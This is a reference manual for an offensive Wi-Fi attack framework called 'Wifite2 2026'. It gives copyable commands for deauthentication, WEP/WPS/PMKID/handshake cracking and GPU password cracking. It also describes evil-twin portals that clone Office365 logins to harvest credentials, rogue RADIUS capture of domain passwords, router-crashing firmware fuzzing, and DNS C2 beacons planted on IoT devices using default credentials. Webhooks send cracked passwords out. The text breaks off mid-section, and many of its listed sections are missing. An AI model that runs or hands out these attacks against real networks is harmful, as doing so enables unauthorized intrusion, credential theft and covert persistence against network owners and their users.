# Wifite2 2026 — Complete Reference Guide

> **The one document that contains everything.** Architecture, setup, attacks, operation, web dashboard, wardriving, drone deployment, cloud cracking, maintenance, troubleshooting, and real-world scenarios. If this is the only document you read, you have everything you need.

---

# TABLE OF CONTENTS

**Part I — Overview**
- [What Is Wifite2 2026?](#part-i--overview)
- [What's New in 2026](#whats-new-in-2026)
- [Legal Notice](#legal-notice)

**Part II — Installation**
- [Linux Arch/Manjaro](#linux-archmanjaro)
- [Kali Linux / Parrot OS](#kali-linux--parrot-os)
- [Ubuntu / Debian](#ubuntu--debian)
- [macOS](#macos)
- [Windows WSL2](#windows-wsl2)
- [Raspberry Pi Zero / Pi 4](#raspberry-pi-zero--pi-4)

**Part III — Hardware**
- [Wireless Adapters](#wireless-adapters)
- [GPU for Cracking](#gpu-for-cracking)
- [GPS Devices](#gps-devices)
- [Software Defined Radio (HackRF)](#software-defined-radio-hackrf)
- [Multiple Adapters (Swarm)](#multiple-adapters-swarm)

**Part IV — Architecture**
- [System Overview](#system-overview)
- [Module Map](#module-map)
- [Data Flow](#data-flow)
- [Thread Model](#thread-model)

**Part V — Attack Vectors (Deep Technical)**
- [WEP](#wep-cracking-trivially-broken)
- [WPS Pixie Dust](#wps-pixie-dust-0-30-seconds)
- [PMKID Clientless](#pmkid-clientless)
- [WPA/WPA2 Handshake](#wpawpa2-4-way-handshake)
- [WPA3 Transition Mode](#wpa3-transition-mode-attack)
- [WPA-Enterprise 802.1X](#wpa-enterprise--8021x-rogue-radius)
- [Evil Twin / Captive Portal](#evil-twin--captive-portal)
- [SDR Raw RF Attacks](#sdr-raw-rf-attacks)
- [Firmware Fuzzing](#firmware-fuzzing)
- [DNS C2 Persistence](#dns-c2-persistence)

**Part VI — First Run & Operation**
- [First Launch Walkthrough](#first-launch-walkthrough)
- [CLI Reference](#cli-reference)
- [Understanding Output](#understanding-output)
- [Selecting Targets](#selecting-targets)
- [Attack Modes](#attack-modes)

**Part VII — AI Attack Strategy**
- [How ML Strategy Works](#how-ml-strategy-works)
- [Reading AI Recommendations](#reading-ai-recommendations)
- [Teaching the AI](#teaching-the-ai)

**Part VIII — Cracking Pipeline**
- [Stage 1: Quick Crack](#stage-1-quick-crack)
- [Stage 2: Full Wordlist](#stage-2-full-wordlist)
- [Stage 3: Rule Mutations](#stage-3-rule-mutations)
- [Stage 4: Cloud GPU](#stage-4-cloud-gpu)
- [Wordlist Sources & Strategy](#wordlist-sources--strategy)

**Part IX — Web Dashboard**
- [Dashboard Setup](#dashboard-setup)
- [Real-Time Controls](#real-time-controls)
- [Remote Access](#remote-access)
- [Wardriving Map](#wardriving-map)

**Part X — Advanced Modes**
- [Multi-Adapter Swarm Mode](#multi-adapter-swarm-mode)
- [Headless Drone Mode (Pi)](#headless-drone-mode-pi)
- [WPA-Enterprise Mode](#wpa-enterprise-mode)
- [DNS C2 Post-Exploitation](#dns-c2-post-exploitation-1)
- [GPS Wardriving](#gps-wardriving)

**Part XI — Data & Results**
- [Where Everything Is Saved](#where-everything-is-saved)
- [Export Formats](#export-formats)
- [Working with Captured Data](#working-with-captured-data)

**Part XII — Maintenance**
- [Update Schedule](#update-schedule)
- [Database Cleanup](#database-cleanup)
- [Adapter & Driver Updates](#adapter--driver-updates)

**Part XIII — Troubleshooting**
- [Diagnostic Checklist](#diagnostic-checklist)
- [Common Errors](#common-errors)

**Part XIV — Real-World Scenarios**
- [Scenario 1: Home Network Audit](#scenario-1-home-network-audit)
- [Scenario 2: Corporate Pentest](#scenario-2-corporate-pentest)
- [Scenario 3: Wardriving Campaign](#scenario-3-wardriving-campaign)
- [Scenario 4: Drone Survey](#scenario-4-drone-survey)

**Part XV — Quick Reference**
- [Cheat Sheet](#cheat-sheet)

---

# PART I — OVERVIEW

## What Is Wifite2 2026?

Wifite2 2026 is an automated Wi-Fi security auditing framework for professional penetration testers. It orchestrates the entire attack pipeline — scanning, target selection, attack execution, password cracking, and post-exploitation — into a single command.

**Original Wifite2** automated WPA/WPA2 attacks against home networks.

**Wifite2 2026** adds:
- Corporate 802.1X / WPA-Enterprise attacks
- AI-powered attack decision engine
- Real-time web dashboard
- GPS wardriving with interactive map
- Multi-adapter swarm scanning
- Drone/Pi headless deployment
- DNS C2 persistence
- Hardware SDR RF injection
- Firmware fuzzing
- Cloud GPU cracking

## What's New in 2026

| Module | What it does |
|--------|-------------|
| `attack/wpa_enterprise.py` | Rogue RADIUS → MS-CHAPv2 hash → AD password |
| `util/portal_cloner.py` | Evil twin with pixel-perfect Portal clones |
| `util/sdr_integration.py` | HackRF raw 802.11 frame injection |
| `util/frame_fuzzer.py` | Crash router firmware → force handshake |
| `util/dns_tunnel.py` | Post-exploit DNS C2 + IoT persistence |
| `util/swarm_manager.py` | N adapters × N channels simultaneously |
| `util/ml_strategy.py` | AI scores and picks optimal attack per target |
| `util/headless_mode.py` | Pi daemon + GPIO trigger + webhook |
| `util/wardriver.py` | GPS-tagged network SQLite + KML/CSV export |
| `ui/web/warmap.html` | Live Leaflet.js wardriving heatmap |
| `ui/web_dashboard.py` | FastAPI real-time attack dashboard |

## Legal Notice

> **This tool is for authorized security testing only.**
>
> Laws vary by jurisdiction. In most countries, accessing networks you do not own or have explicit written permission to test is a criminal offense. Jamming RF frequencies, injecting EAP credentials, and deploying DNS tunnels on systems without authorization may constitute:
>
> - Computer Fraud and Abuse Act (USA)
> - Computer Misuse Act (UK)
> - EU Directive on Attacks Against Information Systems
> - Local telecommunications law criminal offenses
>
> You are responsible for ensuring you have proper authorization before using any feature of this tool.

---

# PART II — INSTALLATION

## Linux Arch/Manjaro

```bash
# 1. Update system
sudo pacman -Syu

# 2. Core attack tools
sudo pacman -S aircrack-ng hcxtools hcxdumptool hashcat reaver mdk4 nmap

# 3. WPA-Enterprise (AUR)
yay -S hostapd-wpe  # or: paru -S hostapd-wpe

# 4. Python dependencies
sudo pacman -S python python-pip
pip install --user fastapi uvicorn websockets requests scapy pyserial gps3

# 5. Clone and run
git clone https://github.com/kimocoder/wifite2.git && cd wifite2
sudo python3 wifite.py
```

## Kali Linux / Parrot OS

```bash
sudo apt update && sudo apt full-upgrade -y
sudo apt install -y aircrack-ng hcxdumptool hcxtools hashcat reaver bully \
    mdk4 hostapd-wpe asleap sshpass nmap

pip3 install fastapi uvicorn websockets requests scapy pyserial gps3

git clone https://github.com/kimocoder/wifite2.git && cd wifite2
sudo python3 wifite.py
```

## Ubuntu / Debian

```bash
sudo apt update
sudo apt install -y python3 python3-pip git aircrack-ng hcxdumptool \
    hcxtools hashcat reaver mdk4 nmap net-tools iw rfkill sshpass

# hostapd-wpe (build from source)
sudo apt install -y build-essential libssl-dev libnl-3-dev libnl-genl-3-dev pkg-config
git clone https://github.com/OpenSecurityResearch/hostapd-wpe && cd hostapd-wpe/hostapd
cp defconfig .config && make -j$(nproc) && sudo make install && cd ../..

pip3 install --user fastapi uvicorn websockets requests scapy pyserial gps3
git clone https://github.com/kimocoder/wifite2.git && cd wifite2
sudo python3 wifite.py
```

## macOS

```bash
# Homebrew
brew install aircrack-ng hashcat python3 git hcxtools

# Python
pip3 install fastapi uvicorn requests scapy

git clone https://github.com/kimocoder/wifite2.git && cd wifite2
# Limited functionality — monitor mode requires compatible USB adapter
sudo python3 wifite.py
```

## Windows WSL2

```powershell
# 1. Enable WSL2 (as Administrator)
wsl --install
# Restart, then open Kali from Store
```

In WSL2/Kali:
```bash
sudo apt update && sudo apt install -y aircrack-ng hashcat hcxtools python3-pip
pip3 install fastapi uvicorn scapy requests
git clone https://github.com/kimocoder/wifite2.git && cd wifite2
sudo python3 wifite.py
```

For wireless injection on Windows 11:
```powershell
# Install USBIPD-WIN, then:
usbipd bind --busid 2-3
usbipd attach --wsl --busid 2-3
```

## Raspberry Pi Zero / Pi 4

```bash
sudo apt update && sudo apt install -y aircrack-ng hcxdumptool hcxtools \
    hashcat python3 python3-pip gpsd gpsd-clients

pip3 install fastapi uvicorn requests scapy gps3 pyserial RPi.GPIO

# Optimize for Pi (reduce memory usage)
sudo python3 wifite.py --headless --no-web -i wlan1

# Generate systemd service for auto-start
python3 -c "from wifite.util.headless_mode import generate_systemd_service; generate_systemd_service()"
sudo systemctl enable wifite-headless && sudo systemctl start wifite-headless
```

---

# PART III — HARDWARE

## Wireless Adapters

| Adapter | Chipset | Monitor | Inject | 5GHz | Notes |
|---------|---------|---------|--------|------|-------|
| Alfa AWUS036ACH | RTL8812AU | ✅ | ✅ | ✅ | Best all-around |
| Alfa AWUS1900 | RTL8814AU | ✅ | ✅ | ✅ | Best range |
| Alfa AWUS036NHA | AR9271 | ✅ | ✅ | ❌ | Budget 2.4GHz |
| TP-Link TL-WN722N **v1 ONLY** | AR9271 | ✅ | ✅ | ❌ | v2/v3 don't inject |
| Panda PAU09 | RT5572 | ✅ | ✅ | ✅ | Compact |

### Install RTL8812AU driver (Alfa ACH)
```bash
sudo apt install -y dkms
git clone https://github.com/aircrack-ng/rtl8812au.git && cd rtl8812au
sudo make dkms_install
# Verify:
iw list | grep -i monitor
```

### Verify injection works
```bash
sudo airmon-ng start wlan1
sudo aireplay-ng --test wlan1mon
# Expected: "Injection is working!"
```

## GPU for Cracking

| GPU | WPA2 H/s (hc22000) |
|-----|---------------------|
| RTX 4090 | ~2,000,000 |
| RTX 3080 | ~900,000 |
| RTX 3060 | ~450,000 |
| RX 7900 XTX | ~1,200,000 |

```bash
# Verify GPU is detected:
hashcat -I
# Expected output lists GPU device(s)
```

## GPS Devices

Any **NMEA-compatible USB GPS dongle** works:
- u-blox 7, 8, or 9 series (widely available, ~$15)
- GlobalSat BU-353S4
- Garmin GPS 18x USB

Connect → appears as `/dev/ttyUSB0` or `/dev/ttyACM0`.

Or use **gpsd daemon** for more flexibility:
```bash
sudo apt install gpsd gpsd-clients
sudo gpsd /dev/ttyUSB0 -F /var/run/gpsd.sock
gpsmon  # verify fix
```

## Software Defined Radio (HackRF)

```bash
# Install tools
sudo apt install -y hackrf gnuradio gr-ieee802-11 soapysdr-module-hackrf
pip3 install SoapySDR

# Verify HackRF detected
hackrf_info
SoapySDRUtil --find  # should list HackRF One
```

## Multiple Adapters (Swarm)

For swarm mode, buy 3–5 identical adapters (same chipset = same driver, simpler):
```bash
# After connecting all:
iwconfig | grep "IEEE 802.11"  # lists all adapters
# Use --swarm flag:
sudo python3 wifite.py --swarm
```

---

# PART IV — ARCHITECTURE

## System Overview

```
┌────────────────────────────────────────────────────────────────────────┐
│                         WIFITE2 2026 ENGINE                            │
│                                                                        │
│  CLI/Headless ──► Configuration ──► Main Loop                         │
│                                           │                            │
│                    ┌──────────────────────▼────────────────────────┐  │
│                    │             SCAN PHASE                         │  │
│                    │  airodump-ng (per adapter) → Target list       │  │
│                    │  SwarmManager: N adapters × N channels         │  │
│                    └──────────────────────┬────────────────────────┘  │
│                                           │                            │
│                    ┌──────────────────────▼────────────────────────┐  │
│                    │            AI STRATEGY                         │  │
│                    │  AttackBrain.recommend() → scored attack list  │  │
│                    │  Historical SQLite blending                    │  │
│                    └──────────────────────┬────────────────────────┘  │
│                                           │                            │
│                    ┌──────────────────────▼────────────────────────┐  │
│                    │           ATTACK EXECUTION                     │  │
│                    │  WEP | WPS Pixie | PMKID | Handshake | 802.1X │  │
│                    │  SDR inject | Frame fuzz | Evil Twin           │  │
│                    └──────────────────────┬────────────────────────┘  │
│                                           │                            │
│                    ┌──────────────────────▼────────────────────────┐  │
│                    │           CRACK PIPELINE                       │  │
│                    │  Vendor defaults → ESSID → OSINT → Cloud GPU  │  │
│                    │  hashcat -m 22000 / -m 5600                   │  │
│                    └──────────────────────┬────────────────────────┘  │
│                                           │                            │
│              ┌────────────────────────────▼─────────────────────────┐ │
│              │                   RESULTS + POST-EX                   │ │
│              │  cracked.txt | wardriver.db | wpe_*.txt | creds.jsonl │ │
│              │  DNS C2 beacon deployment on internal IoT devices     │ │
│              └──────────────────────────────────────────────────────┘ │
│                                                                        │
│  INTERFACES:  Web Dashboard (FastAPI:8080) | Warmap (HTTP:8081)       │
│               Terminal TUI | Headless logs | GPIO LEDs | Webhook      │
└────────────────────────────────────────────────────────────────────────┘
```

## Module Map

```
wifite2/wifite/
├── args.py + config.py          ← Global config singleton
├── model/                       ← Target, Client, Handshake objects
├── tools/                       ← External tool wrappers (airodump, hashcat...)
├── attack/                      ← Attack orchestrators
│   ├── wep.py                   ← WEP
│   ├── wpa.py                   ← WPA/WPA2 main orchestrator
│   ├── wps.py                   ← WPS Pixie/PIN
│   ├── pmkid.py                 ← PMKID clientless
│   └── wpa_enterprise.py [NEW]  ← 802.1X rogue RADIUS
├── util/
│   ├── stealth_deauth.py [NEW]  ← PMF-aware rate-limited deauth
│   ├── osint_wordlist.py [NEW]  ← Smart ESSID wordlist gen
│   ├── smart_crack.py [NEW]     ← 4-stage crack pipeline
│   ├── cloud_crack.py [NEW]     ← Remote GPU API client
│   ├── portal_cloner.py [NEW]   ← Evil twin captive portal
│   ├── sdr_integration.py [NEW] ← HackRF raw RF
│   ├── frame_fuzzer.py [NEW]    ← Firmware crash
│   ├── dns_tunnel.py [NEW]      ← DNS C2 persistence
│   ├── swarm_manager.py [NEW]   ← Multi-adapter swarm
│   ├── ml_strategy.py [NEW]     ← AI attack recommender
│   ├── headless_mode.py [NEW]   ← Pi/drone daemon
│   └── wardriver.py [NEW]       ← GPS wardriving DB
└── ui/
    ├── web_dashboard.py [NEW]   ← FastAPI backend
    └── web/
        ├── index.html [NEW]     ← Attack dashboard SPA
        └── warmap.html [NEW]    ← Wardriving heatmap
```

## Data Flow

```
1. airodump-ng CSV
       ↓
2. Target object (bssid, essid, enc, channel, signal, clients)
       ↓
3. AttackBrain.recommend() → AttackRecommendation
       ↓
4. Attack module → external tool subprocess
       ↓
5a. Capture file (.cap / .hc22000 / hostapd-wpe log)
       ↓
5b. SmartCrack.quick_crack() → hashcat → password
       ↓
6. cracked.txt + WebSocket push + wardriver.mark_cracked() + webhook
       ↓
7. (optional) dns_tunnel: scan LAN → deploy C2 beacon on IoT device
```

## Thread Model

```
Main Thread          GPS Thread       Attack Thread      FastAPI Thread
    │                    │                 │                   │
 scan loop          poll GPS          run attack          HTTP + WS server
    │                    │                 │                   │
    └──────────── DashboardState ──────────┘                   │
                   (thread-safe)                               │
                        │                                      │
                        └──────── asyncio event loop ──────────┘
                                  (WebSocket broadcast)
```

---

# PART V — ATTACK VECTORS (DEEP TECHNICAL)

## WEP Cracking (trivially broken)

**Protocol:** RC4 stream cipher with 24-bit IV (Initialization Vector, sent plaintext with each frame).

When two packets share the same IV (collision happens after ~5,000 packets statistically), XOR-ing them cancels the key stream. Enough collisions → statistical recovery of the 40-bit or 104-bit WEP key.

```bash
# 1. Capture IVs
airodump-ng --channel 6 --bssid AP_MAC -w capture wlan1mon

# 2. Accelerate with ARP replay (if low traffic)
aireplay-ng -3 -b AP_MAC -h YOUR_MAC wlan1mon

# 3. Crack at 50,000+ IVs
aircrack-ng -b AP_MAC capture-01.cap
# Time: <5 seconds for 40-bit key, <30 seconds for 104-bit
```

## WPS Pixie Dust (0–30 seconds)

**Flaw:** Broadcom/Ralink/Realtek WPS implementations generate E-S1 and E-S2 (nonces that should be cryptographically random) with weak entropy (timestamp, fixed seed).

```
M1–M3 exchange reveals: E-S1, E-S2, E-Hash1, E-Hash2, PKe, PKr
Pixie offline: brute-force E-S1/E-S2 space → verify against hashes → WPS PIN → PSK
```

```bash
reaver -i wlan1mon -b AP_MAC -K 1 -vv
# K 1 = Pixie Dust mode, -vv = verbose
```

## PMKID Clientless

**Key insight:** `PMKID = HMAC-SHA1-128(PMK, "PMK Name" || AP_MAC || STA_MAC)` is sent in the first EAPOL frame during any association. No client needed — just send a probe.

1. Capture PMKID (hcxdumptool passive listen)
2. Convert to hashcat format (hcxpcapngtool)
3. Crack: `hashcat -m 22000 hash.hc22000 wordlist.txt`
   - For each candidate: compute PMK → compute PMKID → compare

## WPA/WPA2 4-Way Handshake

```
AP → Client: EAPOL M1 (ANonce)
Client → AP: EAPOL M2 (SNonce, MIC)     ← we need this
AP → Client: EAPOL M3 (GTK encrypted)  ← and this
Client → AP: EAPOL M4 (ACK)

PTK = PRF(PMK, ANonce||SNonce||AP_MAC||STA_MAC)
MIC = HMAC-SHA1(PTK, M2_bytes)

Crack: for each candidate:
  PMK = PBKDF2(candidate, ESSID, 4096, 32)
  PTK = PRF(PMK, captured_nonces, captured_MACs)
  if HMAC-SHA1(PTK, M2_bytes) == captured_MIC → FOUND
```

```bash
# Deauth to force reconnect:
aireplay-ng -0 2 -a AP_MAC -c CLIENT_MAC wlan1mon
# Capture:
airodump-ng --bssid AP_MAC --channel 6 -w cap wlan1mon
# Crack:
hashcat -m 22000 cap.hc22000 rockyou.txt -w 4
```

## WPA3 Transition Mode Attack

Most "WPA3" networks support WPA2/WPA3 simultaneously. The attack:
1. Ignore WPA3 in the RSN IE
2. Associate as a WPA2 client
3. PMKID or handshake capture works normally
4. Crack as WPA2

## WPA-Enterprise / 802.1X Rogue RADIUS

**Target:** corporate networks using PEAP-MSCHAPv2 (Windows domain credentials for Wi-Fi).

```
Evil AP (hostapd-wpe) → Accepts PEAP connection → captures MSCHAPv2 challenge/response
→ Offline crack: hashcat -m 5600 → Active Directory password
```

**What you get:** Employee's domain password (used for VPN, email, SharePoint, RDP).

## Evil Twin / Captive Portal

```
Setup:
  hostapd → open AP, same SSID as target
  dnsmasq → DHCP + wildcard DNS → our IP
  Python HTTP server → serves cloned portal

Flow:
  Client auto-connects → gets DHCP → all DNS → captive portal IP
  Client opens browser → portal_cloner.py serves cloned Office365 login
  Client submits credentials → /capture → logged to captured_creds.jsonl
  Client silently redirected to real internet (no suspicion)
```

## SDR Raw RF Attacks

```python
# HackRF raw deauth
sdr = SDRController(device_type='hackrf')
sdr.deauth_target(target_bssid='AA:BB:CC:DD:EE:FF', channel=6)
# Bypasses: MAC restrictions, driver rate limits, channel locks
```

## Firmware Fuzzing

```
Normal beacon: SSID tag [ID=0x00][Len=0x0E][14 bytes]
Fuzz beacon:   SSID tag [ID=0x00][Len=0xFF][255 random bytes]

AP driver: memcpy(ssid_buf[32], frame + offset, 255)  ← stack overflow
```

5 attack types: oversized SSID, auth buffer overflow, Broadcom CVE action frames, malformed probes, deauth storm.

## DNS C2 Persistence

After cracking, deploy a beacon on internal IoT:
```
1. nmap LAN (10.0.0.0/24) → find SSH/Telnet open
2. SSH with 12 default cred pairs → execute stager
3. Stager: cron job every 60s → DNS A query to your server
4. Server extracts commands from subdomain, returns TXT records
5. Stager decodes → executes → encodes response → DNS
```

Port used: 53 UDP — passes every corporate firewall.

---

# PART VI — FIRST RUN & OPERATION

## First Launch Walkthrough

```bash
# Step 1: Kill interfering processes
sudo airmon-ng check kill

# Step 2: Start (auto-detect interface)
sudo python3 wifite.py

# Wifite will:
# → detect wireless interface (e.g., wlan1)
# → enable monitor mode (creates wlan1mon)
# → begin scanning
# → display target table
# → wait for Ctrl+C or auto-attack
```

**Display:**
```
 #    ESSID                BSSID              PWER  CH  AUTH  WPS  CLT
──────────────────────────────────────────────────────────────────────────
 1    TP-Link_Abcd         AA:BB:CC:DD:EE:FF   -45   1  WPA2  2.0  0
 2    HomeNetwork          11:22:33:44:55:66   -55   6  WPA2       3
 3    Corp-Guest           CC:DD:EE:FF:00:11   -60   6  WPA2       12
```

**Select target:**
```
Select targets (e.g. 1,3 or 'all'): 2
```

## CLI Reference

```bash
sudo python3 wifite.py [OPTIONS]

# Interface
-i wlan1mon             Specify interface
--kill                  Auto-kill interfering processes

# Target filter
--all                   Attack all targets
--wpa / --wpa2          WPA/WPA2 only
--wps                   WPS-enabled only
--wep                   WEP only
--bssid AA:BB:CC        Specific AP
--essid "Name"          Specific ESSID
--attack-min-power -70  Skip weak targets

# Attack control
--pmkid                 Enable PMKID
--no-pmkid              Disable PMKID
--no-deauth             Passive only
--wps-pixie             Enable Pixie Dust
--wps-pin               Enable PIN brute force
--no-wps                Disable WPS

# Cracking
--dict /path/words.txt  Wordlist
--hashcat               Use hashcat (GPU)
--skip-crack            Don't crack, save captures only

# 2026 features
--web                   Start web dashboard
--web-port 8080         Dashboard port
--gps                   Enable GPS wardriving
--warmap-port 8081      Warmap port
--swarm                 Multi-adapter swarm mode
--headless              No terminal UI (daemon)
--gpio                  GPIO button trigger (Pi)
--timer 300             Auto-start after delay
--webhook URL           POST results to webhook
--wpa-enterprise        Rogue RADIUS mode
--cloud-endpoint URL    Remote GPU API
--cloud-key TOKEN       API auth token
--fuzz                  Firmware fuzzer
--portal-clone          Evil twin + captive portal
--sdr                   SDR/HackRF mode

# Info
--cracked               Show previously cracked networks
--check file.cap        Validate handshake capture
--crack file.hc22000    Crack existing capture file
--version               Show version
```

## Understanding Output

```
[*] = Information (neutral)
[+] = Success / positive event
[!] = Warning / non-fatal issue
[✗] = Error / failure
```

### Attack sequence example
```
[*] Target: HomeNetwork (11:22:33:44:55:66) ch 6 WPA2
[+] AI: pmkid (72%) — WPA2 clientless; fallback: handshake (67%)
[+] PMKID: listening on wlan1mon ch 6...
[*]   hcxdumptool running, waiting for PMKID...
[+] PMKID captured! (18.3 seconds)
[+] Converting to hashcat format...
[+] SmartCrack: quick pass starting...
[*]   Stage A: vendor OUI defaults (14 candidates)... no match
[*]   Stage B: ESSID micro-wordlist (210 candidates)... no match
[+]   Stage C: OSINT generation...430 candidates
[+]   Stage C: OSINT crack... match found!
[+] Cracked! Key: myhome2024network
[+] Saved to cracked.txt
```

## Selecting Targets

```
By number:     1        → target #1
Multiple:      1,2,3    → three targets
Range:         1-5      → first five
All:           all      → everything found
Quit:          ctrl+c   → exit
```

## Attack Modes

| Mode | Flag | What happens |
|------|------|-------------|
| Interactive | (default) | Shows table, waits for selection |
| Auto-all | `--all` | Attacks every target in signal order |
| PMKID only | `--pmkid --no-deauth` | Stealthy, no injection |
| WPS only | `--wps` | Pixie Dust → PIN |
| Single target | `--bssid MAC` | Focuses on one AP |
| Headless | `--headless` | No UI, daemon mode |

---

# PART VII — AI ATTACK STRATEGY

## How ML Strategy Works

For each target, `AttackBrain.recommend()`:

1. **Extract features:**
   - Encryption type (WPA2/WPA3/WEP/OPEN)
   - WPS enabled + version
   - Number of associated clients
   - Signal strength (dBm)
   - OUI prefix (from BSSID first 3 octets)
   - ESSID classification (business/ISP-default/home/generic)
   - Current hour of day

2. **Score each attack:**
   | Attack | Base score | Key bonuses |
   |--------|-----------|------------|
   | wps_pixie | 0.55 | +0.35 if OUI is known-pixie-vuln |
   | pmkid | 0.70 | +0.15 per 5 clients, +0.10 if signal > -65 |
   | handshake | 0.55 | +0.08 per client, +0.10 if office hours |
   | enterprise | 0.35 | +0.30 if business ESSID keyword |
   | wep | 0.98 | Always — WEP is guaranteed |

3. **Blend with history:** 70% model + 30% historical win rate from SQLite db

4. **Select winner** + generate reasoning string

## Reading AI Recommendations

```
[AI] wps_pixie  ████████████████████ 90% — WPS+known-vuln OUI
[AI] pmkid      ██████████████░░░░░░ 70% — WPA2 clientless; fallback: ...
[AI] handshake  ████████████░░░░░░░░ 60% — 0 clients
```

Bar length = confidence. Wifite runs attacks in score order. If the top attack fails, it automatically falls back to the next.

## Teaching the AI

The AI learns automatically — every attack result is recorded:
```python
brain.record_result(target, attack_type='pmkid', success=True, duration_s=45.2)
```

View learned statistics:
```bash
sqlite3 ~/.wifite/ml_strategy.db \
  "SELECT attack_type, ROUND(AVG(success)*100,1) as win_pct, COUNT(*) FROM attack_history GROUP BY attack_type;"
```

---

# PART VIII — CRACKING PIPELINE

## Stage 1: Quick Crack

Tries fast guesses before launching full wordlist:

**A. Vendor OUI defaults** (~50ms)
```
BSSID: 00:1D:0F:AA:BB:CC → TP-Link
Tries: "admin", "TP-Link", "1234", "tplink123", ...
```

**B. ESSID micro-wordlist** (~200ms)
```
ESSID: "HomeNetwork"
Tries: "HomeNetwork", "homenetwork", "HOMENETWORK", "HomeNetwork1",
       "HomeNetwork2024", "Home@123", "home123", ...
```

**C. OSINT deep wordlist** (~1–2s)
```
ESSID: "StarBucks_Guest" + BSSID: "00:17:3F:..."
Tokenize → star, bucks, guest, starbucks
Brand from OUI → Belkin
Leet speak → st@rbuck$, 5tarbucks
Years → starbucks2024, starbucks2025
Result: 430 candidates
```

**D. Cloud GPU** (if configured)
```
Upload hash.hc22000 to remote server → GPU cracks → returns key
```

## Stage 2: Full Wordlist

```bash
hashcat -m 22000 hash.hc22000 /wordlist.txt -w 4 --status --status-timer 30
```
`-w 4` = maximum GPU workload. At 900,000 H/s, rockyou (14M passwords) completes in ~16 seconds.

## Stage 3: Rule Mutations

Applies transformation rules to the wordlist to cover common patterns:
```bash
hashcat -m 22000 hash.hc22000 /wordlist.txt -r best64.rule -w 4
# best64.rule transforms: capitalize, append numbers, append !, swap chars, ...
```

64 rules × 14M words = 896M candidates. Still fast on GPU.

## Stage 4: Cloud GPU

Your GPU might be a laptop 3060 (450k H/s). Your remote rig might be an RTX 4090 (2M H/s).

```
Local: detect handshake → POST hash to https://gpu-rig:9000/crack
Remote: hashcat runs at 2M H/s → returns key in seconds
Local: receives {"status": "done", "key": "password123"}
```

Setup remote rig:
```bash
# On remote machine with RTX 4090:
pip install fastapi uvicorn
# (Use the server template in wifite/util/cloud_crack.py)
uvicorn cloud_server:app --host 0.0.0.0 --port 9000

# On local wifite machine:
sudo python3 wifite.py --cloud-endpoint https://rig.mydomain.com:9000 \
                       --cloud-key my-secret-token
```

## Wordlist Sources & Strategy

| Wordlist | Size | Get it |
|----------|------|--------|
| rockyou.txt | 14M, 134 MB | `apt install wordlists` → `/usr/share/wordlists/` |
| rockyou2021.txt | 8.4B, 92 GB | GitHub: ohmybahgosh/RockYou2021 |
| SecLists/Passwords | Various | `git clone https://github.com/danielmiessler/SecLists` |
| OSINT (Wifite auto-gen) | 400–600 per target | Auto-generated per target |

**Recommended order:**
1. Smart crack (fast, target-specific — handles ~30% of home networks)
2. rockyou.txt with best64 rules
3. If still failing: cloud GPU with larger wordlist

---

# PART IX — WEB DASHBOARD

## Dashboard Setup

```bash
# Start with dashboard:
sudo python3 wifite.py --web --web-port 8080 --kill

# With both dashboard and wardriving map:
sudo python3 wifite.py --web --web-port 8080 --gps --warmap-port 8081

# Open browser:
# Dashboard: http://localhost:8080
# Warmap:    http://localhost:8081
```

## Real-Time Controls

| UI Element | What it does |
|------------|-------------|
| **⚡ Attack** button | Runs full AI-selected attack pipeline on target |
| **🔇 PMKID** button | PMKID-only (no deauth, completely passive) |
| Signal bars `▂▄▆█` | Signal strength, updates live |
| Progress bar in attack card | % of wordlist processed |
| Hash rate (H/s) | Current hashcat speed |
| Log terminal | Live output from the tool |
| **Copy** on cracked password | Copies to clipboard |

## Remote Access

**Same LAN (phone/tablet):**
```bash
ip addr | grep 'inet ' | grep -v 127   # find your IP
# e.g. 192.168.1.100
open http://192.168.1.100:8080  on phone
```

**Internet (Ngrok, zero setup):**
```bash
ngrok http 8080
# Get URL like: https://abc123.ngrok.io → share with team
```

**VPN (Tailscale, persistent):**
```bash
curl -fsSL https://tailscale.com/install.sh | sh && sudo tailscale up
# Access from any Tailscale device: http://100.x.y.z:8080
```

**Production (Nginx + SSL):**
```nginx
location / {
    proxy_pass http://127.0.0.1:8080;
    proxy_set_header Upgrade $http_upgrade;
    proxy_set_header Connection "upgrade";  # WebSocket!
}
```

## Wardriving Map

```
┌─────────────── WIFITE2 WARMAP ──────────────────────────────────────┐
│ [ALL] [🔑 CRACKED] [🔓 OPEN] [WPA3] [📍 GPS]         [⬇ KML][⬇ CSV] │
├──────────────────────────┬──────────────────────────────────────────┤
│ SIDEBAR                  │                                          │
│                          │   [Map: CartoDB Dark Matter]             │
│ HomeNetwork              │                                          │
│ WPA2  -55dBm             │   🟣 Corp-Guest    🟢 HomeNetwork (PSK!) │
│ 📍 1.2345, 36.789        │      🔵 TP-Link       🔵 OfficeNet       │
│                          │         🔴 OpenAP                       │
│ TP-Link_Abcd             │                                          │
│ WPA2  -67dBm  WPS 2.0   │                                          │
│ 📍 1.2341, 36.788        │                                          │
└──────────────────────────┴──────────────────────────────────────────┘
```

**Pin colors:** 🟢 cracked, 🔴 open, 🟡 WEP, 🔵 WPA2, 🟣 WPA3

**Click any pin** → popup with BSSID, signal, GPS coords, cracked password.

**Auto-refreshes every 5 seconds** as new networks are found.

---

# PART X — ADVANCED MODES

## Multi-Adapter Swarm Mode

```bash
sudo python3 wifite.py --swarm
```

**What changes:**
- Wifite detects all wireless adapters
- Assigns each a fixed channel (1, 6, 11, 36, 149...)
- Runs separate airodump-ng on each
- Merges target lists continuously
- When attack needed: reassigns one adapter to attack, others keep scanning

**Result:** Zero channel-hopping latency. Total capture coverage. In a dense environment with 5 adapters you capture everything simultaneously.

## Headless Drone Mode (Pi)

**Immediate start:**
```bash
sudo python3 wifite.py --headless --kill -i wlan1
```

**GPIO button mode (Pi wiring: PIN17=Start, PIN22=LED):**
```bash
sudo python3 wifite.py --headless --gpio
# Attach button between PIN 17 and GND
# Press to start scan; LED lights up
```

**Timer mode:**
```bash
sudo python3 wifite.py --headless --timer 120  # start after 2 min
```

**Webhook (Slack/Discord/custom):**
```bash
sudo python3 wifite.py --headless \
    --webhook https://hooks.slack.com/services/T.../B.../... 
# When password cracked → JSON POST to webhook
```

**Always-on systemd service:**
```bash
python3 -c "from wifite.util.headless_mode import generate_systemd_service; generate_systemd_service()"
sudo systemctl enable wifite-headless && sudo systemctl start wifite-headless
```

## WPA-Enterprise Mode

```bash
sudo python3 wifite.py --wpa-enterprise --bssid CC:DD:EE:FF:00:11
# or for all enterprise networks:
sudo python3 wifite.py --wpa-enterprise --all
```

**Requirements:** `hostapd-wpe`, `asleap`

**What happens:**
